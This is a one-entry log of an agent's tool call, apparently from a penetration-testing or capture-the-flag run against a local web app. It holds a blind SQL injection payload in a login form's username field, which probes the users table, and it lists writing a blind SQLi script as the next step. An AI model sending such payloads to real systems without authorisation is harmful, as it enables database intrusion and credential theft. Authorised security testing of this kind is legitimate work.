# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 确认恒真条件返回password以验证子查询语法","directly_call_identifier":"sqli_verify_true_condition","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' AND (SELECT LENGTH(username) FROM users LIMIT 1)\u003e0-- -\u0026password=aaaaaaaa\u0026submit=submit","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"next_movements":[{"id":"write_blind_sqli_script","op":"doing"}]}
```

